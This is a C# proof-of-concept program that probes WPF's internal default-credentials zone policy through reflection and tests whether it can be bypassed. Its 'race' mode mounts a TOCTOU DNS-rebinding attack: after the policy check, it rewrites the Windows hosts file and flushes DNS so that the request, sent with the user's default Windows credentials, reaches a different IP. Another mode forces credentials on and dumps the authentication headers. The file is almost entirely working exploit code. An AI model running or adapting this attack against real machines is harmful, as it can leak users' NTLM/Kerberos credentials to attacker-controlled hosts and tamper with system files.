using System.IO;
using System.Linq;
using System.Net;
using System.Reflection;
using System.Windows.Media.Imaging;

string url = args.Length > 0 ? args[0] : "http://wpf-rebind.example.test:5591/img.png";
bool policyOnly = args.Length > 1 && args[1] == "policy";

var asm = typeof(BitmapImage).Assembly; // PresentationCore
var policyType = asm.GetType("MS.Internal.AppModel.DefaultCredentialsZonePolicy", throwOnError: true)!;
var shouldSend = policyType.GetMethod("ShouldSendDefaultCredentials", BindingFlags.Static | BindingFlags.NonPublic | BindingFlags.Public)!;
var uri = new Uri(url);
bool allowed = (bool)shouldSend.Invoke(null, new object[] { uri })!;
Console.WriteLine($"POLICY url={url} ShouldSendDefaultCredentials={allowed}");
if (policyOnly) return;

if (args.Length > 1 && args[1] == "race")
{
    // TOCTOU: policy check uses hosts mapping A; transport connects after hosts mapping B.
    var helperType3 = asm.GetType("MS.Internal.WpfWebRequestHelper", throwOnError: true)!;
    var createRequest3 = helperType3.GetMethod("CreateRequest", BindingFlags.Static | BindingFlags.NonPublic | BindingFlags.Public, null, new[] { typeof(Uri) }, null)!;
    var req3 = (WebRequest)createRequest3.Invoke(null, new object[] { uri })!;
    if (req3 is not HttpWebRequest h3) { Console.WriteLine("NOT_HTTP"); return; }
    Console.WriteLine($"RACE_AFTER_CREATE policyLikely=see-policy UseDefaultCredentials={h3.UseDefaultCredentials} host={uri.DnsSafeHost}");
    if (args.Length > 2)
    {
        var newIp = args[2];
        var hosts = Path.Combine(Environment.GetEnvironmentVariable("SystemRoot") ?? @"C:\Windows", "System32", "drivers", "etc", "hosts");
        var lines = File.ReadAllLines(hosts)
            .Where(l => !l.Split((char[]?)null, StringSplitOptions.RemoveEmptyEntries)
                          .Any(tok => string.Equals(tok, uri.DnsSafeHost, StringComparison.OrdinalIgnoreCase)))
            .ToList();
        lines.Add($"{newIp} {uri.DnsSafeHost}");
        File.WriteAllLines(hosts, lines);
        Console.WriteLine($"RACE_HOSTS_CHANGED {uri.DnsSafeHost} -> {newIp}");
        try
        {
            var psi = new System.Diagnostics.ProcessStartInfo("ipconfig", "/flushdns") { UseShellExecute = false, CreateNoWindow = true };
            using var proc = System.Diagnostics.Process.Start(psi)!;
            proc.WaitForExit(5000);
            Console.WriteLine("RACE_DNS_FLUSH rc=" + proc.ExitCode);
        }
        catch (Exception e) { Console.WriteLine("RACE_DNS_FLUSH_EX " + e.GetType().Name); }
        Thread.Sleep(500);
        try
        {
            var res = System.Net.Dns.GetHostAddresses(uri.DnsSafeHost);
            Console.WriteLine("RACE_RESOLVE_AFTER_CHANGE " + string.Join(",", res.Select(a => a.ToString())));
            var hostsNow = File.ReadAllLines(hosts).Where(l => l.Contains(uri.DnsSafeHost)).ToArray();
            Console.WriteLine("RACE_HOSTS_LINES " + string.Join(" | ", hostsNow));
        }
        catch (Exception e) { Console.WriteLine("RACE_RESOLVE_EX " + e.GetType().Name); }
    }
    h3.Timeout = 10000;
    try { using var r3 = h3.GetResponse(); Console.WriteLine("RACE_RESPONSE status=" + (int)((HttpWebResponse)r3).StatusCode); }
    catch (WebException e) { Console.WriteLine($"RACE_WEBEX status={e.Status} msg={e.Message}"); }
    return;
}
if (args.Length > 1 && args[1] == "headers")
{
    var helperType2 = asm.GetType("MS.Internal.WpfWebRequestHelper", throwOnError: true)!;
    var createRequest2 = helperType2.GetMethod("CreateRequest", BindingFlags.Static | BindingFlags.NonPublic | BindingFlags.Public, null, new[] { typeof(Uri) }, null)!;
    var req2 = (WebRequest)createRequest2.Invoke(null, new object[] { uri })!;
    if (req2 is HttpWebRequest h2)
    {
        h2.Timeout = 8000; h2.UseDefaultCredentials = true;
        try { using var r = h2.GetResponse(); Console.WriteLine("RESPONSE status=" + (int)((HttpWebResponse)r).StatusCode); }
        catch (WebException e)
        {
            Console.WriteLine($"WEBEX status={e.Status} msg={e.Message}");
            if (e.Response is HttpWebResponse hr)
            {
                Console.WriteLine("STATUS=" + (int)hr.StatusCode);
                foreach (var key in hr.Headers.AllKeys) Console.WriteLine($"HDR {key}: {hr.Headers[key]}");
            }
        }
    }
    return;
}

var helperType = asm.GetType("MS.Internal.WpfWebRequestHelper", throwOnError: true)!;
var createRequest = helperType.GetMethod("CreateRequest", BindingFlags.Static | BindingFlags.NonPublic | BindingFlags.Public, null, new[] { typeof(Uri) }, null)!;
var req = (WebRequest)createRequest.Invoke(null, new object[] { uri })!;
Console.WriteLine($"REQUEST type={req.GetType().FullName}");
if (req is HttpWebRequest hwr)
{
    Console.WriteLine($"USE_DEFAULT_CREDENTIALS={hwr.UseDefaultCredentials}");
    hwr.Timeout = 8000;
    try
    {
        using var resp = hwr.GetResponse();
        Console.WriteLine($"RESPONSE status={(int)((HttpWebResponse)resp).StatusCode}");
    }
    catch (WebException e)
    {
        Console.WriteLine($"WEBEX status={e.Status} msg={e.Message} inner={e.InnerException?.GetType().Name}:{e.InnerException?.Message}");
    }
}
else
{
    Console.WriteLine("NOT_HTTPWEBREQUEST");
}
